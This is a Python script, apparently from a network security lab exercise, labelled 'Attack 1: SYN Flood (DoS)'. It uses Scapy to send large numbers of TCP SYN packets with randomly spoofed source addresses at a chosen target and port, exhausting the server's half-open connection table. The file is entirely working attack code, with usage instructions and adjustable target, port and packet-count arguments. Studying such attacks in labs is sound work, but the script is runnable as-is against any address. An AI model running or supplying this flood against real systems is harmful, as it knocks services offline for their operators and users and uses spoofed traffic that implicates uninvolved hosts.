#!/usr/bin/env python3
"""
Attack 1: SYN Flood (DoS)
==========================
Sends a high volume of TCP SYN packets with spoofed source IPs to exhaust
the target server's half-open connection table.

Topology context:
  Attacker : internet (10.2.0.2)
  Target   : any DMZ server, e.g. http (10.12.0.10) port 80

Usage:
  sudo python3 attack1_syn_flood.py --target 10.12.0.10 --port 80 --count 10000 --verbose
"""

import argparse
import random
from scapy.all import IP, TCP, send

def random_ip():
    return ".".join(str(random.randint(1, 254)) for _ in range(4))

def syn_flood(target_ip, target_port, count, verbose):
    print(f"[*] SYN flood → {target_ip}:{target_port}  ({count} packets, spoofed src IPs)")
    for i in range(1, count + 1):
        pkt = IP(src=random_ip(), dst=target_ip) / \
              TCP(sport=random.randint(1024, 65535),
                  dport=target_port,
                  flags="S",
                  seq=random.randint(0, 2**32 - 1))
        send(pkt, verbose=False)
        if verbose and i % 500 == 0:
            print(f"  {i}/{count} packets sent…")
    print(f"[+] Done. {count} SYN packets sent.")

if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="SYN Flood DoS (Scapy)")
    ap.add_argument("--target", default="10.12.0.10", help="Target IP (default: http 10.12.0.10)")
    ap.add_argument("--port",   type=int, default=80,  help="Target TCP port (default: 80)")
    ap.add_argument("--count",  type=int, default=5000,help="Packet count (default: 5000)")
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()
    syn_flood(args.target, args.port, args.count, args.verbose)
